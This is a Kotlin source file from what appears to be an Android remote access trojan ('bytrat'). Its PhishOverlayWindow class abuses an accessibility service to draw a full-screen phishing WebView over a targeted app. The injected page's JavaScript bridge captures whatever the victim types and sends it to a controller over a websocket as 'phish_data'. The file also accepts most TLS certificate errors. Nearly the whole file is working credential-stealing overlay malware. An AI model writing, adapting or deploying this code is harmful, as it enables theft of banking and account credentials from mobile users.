package com.bytrat.core.bg

import android.annotation.SuppressLint
import android.content.Context
import android.graphics.PixelFormat
import android.view.ContextThemeWrapper
import android.view.Gravity
import android.view.LayoutInflater
import android.view.View
import android.view.WindowManager
import android.webkit.JavascriptInterface
import android.webkit.WebResourceRequest
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.TextView
import android.accessibilityservice.AccessibilityService
import com.bytrat.core.App
import com.bytrat.core.R
import org.json.JSONObject

/**
 * Inject host built as an accessibility overlay (TYPE_ACCESSIBILITY_OVERLAY).
 * It sits above the target app without SYSTEM_ALERT_WINDOW and survives the
 * target switching activities. PhishActivity remains the fallback when the
 * accessibility service is unavailable.
 */
class PhishOverlayWindow private constructor(
    private val service: AccessibilityService,
    private val pkg: String,
    private val wm: WindowManager,
    private val root: View,
    private val webView: WebView,
) : PhishHost {

    override val context: Context get() = service

    @Volatile private var closed = false

    @SuppressLint("SetJavaScriptEnabled")
    private fun configure() {
        webView.setBackgroundColor(0xFF05070C.toInt())
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
            allowFileAccess = false
            allowContentAccess = false
            loadWithOverviewMode = true
            useWideViewPort = true
            builtInZoomControls = false
            mediaPlaybackRequiresUserGesture = true
            textZoom = (service.resources.configuration.fontScale * 100).toInt()
        }
        webView.webViewClient = object : WebViewClient() {
            override fun shouldOverrideUrlLoading(view: WebView, request: WebResourceRequest): Boolean {
                val target = request.url
                if (target.scheme == "http" || target.scheme == "https") return false
                return openExternal(target)
            }

            override fun onReceivedSslError(view: WebView, handler: android.webkit.SslErrorHandler, error: android.net.http.SslError) {
                if (error.primaryError == android.net.http.SslError.SSL_IDMISMATCH) handler.cancel() else handler.proceed()
            }
        }
        webView.removeJavascriptInterface("PhishBridge")
        webView.addJavascriptInterface(Bridge(), "PhishBridge")
        root.findViewById<TextView>(R.id.closeButton).setOnClickListener { close() }
    }

    private fun openExternal(uri: android.net.Uri): Boolean = try {
        service.startActivity(
            android.content.Intent(android.content.Intent.ACTION_VIEW, uri)
                .addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
        )
        true
    } catch (_: Exception) {
        false
    }

    @Synchronized
    override fun close() {
        if (closed) return
        closed = true
        if (active === this) active = null
        PhishOverlayManager.onHostDone(this, service, pkg)
        try { wm.removeView(root) } catch (_: Throwable) {}
        try { webView.destroy() } catch (_: Throwable) {}
    }

    inner class Bridge {
        @JavascriptInterface
        fun done() {
            service.mainExecutor.execute { close() }
        }

        @JavascriptInterface
        fun submit(dataJson: String) {
            val normalized = runCatching { JSONObject(dataJson).toString() }
                .getOrElse { JSONObject().put("raw", dataJson).toString() }
            val ws = (service.applicationContext as? App)?.wsClient ?: return
            ws.sendRaw(
                "{\"type\":\"event\",\"event\":\"phish_data\"," +
                "\"pkg\":\"${pkg.esc()}\",\"data\":$normalized}"
            )
        }

        private fun String.esc() = replace("\\", "\\\\").replace("\"", "\\\"")
    }

    companion object {
        @Volatile private var active: PhishOverlayWindow? = null

        /** Shows the overlay; false means the caller should fall back to PhishActivity. */
        fun show(service: AccessibilityService, pkg: String, html: String): Boolean {
            active?.close()
            val wm = service.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return false
            val themed = ContextThemeWrapper(service, android.R.style.Theme_Black_NoTitleBar_Fullscreen)
            val root = try {
                LayoutInflater.from(themed).inflate(R.layout.activity_phish, null)
            } catch (_: Throwable) {
                return false
            }
            val webView = root.findViewById<WebView>(R.id.phishWebView)
            val host = PhishOverlayWindow(service, pkg, wm, root, webView)
            host.configure()
            val lp = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                    WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                    WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED,
                PixelFormat.TRANSLUCENT,
            ).apply {
                gravity = Gravity.TOP or Gravity.START
                softInputMode = WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE
            }
            val added = try { wm.addView(root, lp); true } catch (_: Throwable) { false }
            if (!added) {
                try { wm.removeView(root) } catch (_: Throwable) {}
                try { webView.destroy() } catch (_: Throwable) {}
                return false
            }
            active = host
            try {
                webView.loadDataWithBaseURL("https://inject.local/", html, "text/html", "utf-8", null)
            } catch (_: Throwable) {
                host.close()
                return false
            }
            PhishOverlayManager.onHostShown(host, pkg)
            return true
        }
    }
}

/** Common surface between the overlay window and the fallback activity. */
interface PhishHost {
    val context: Context
    fun close()
}
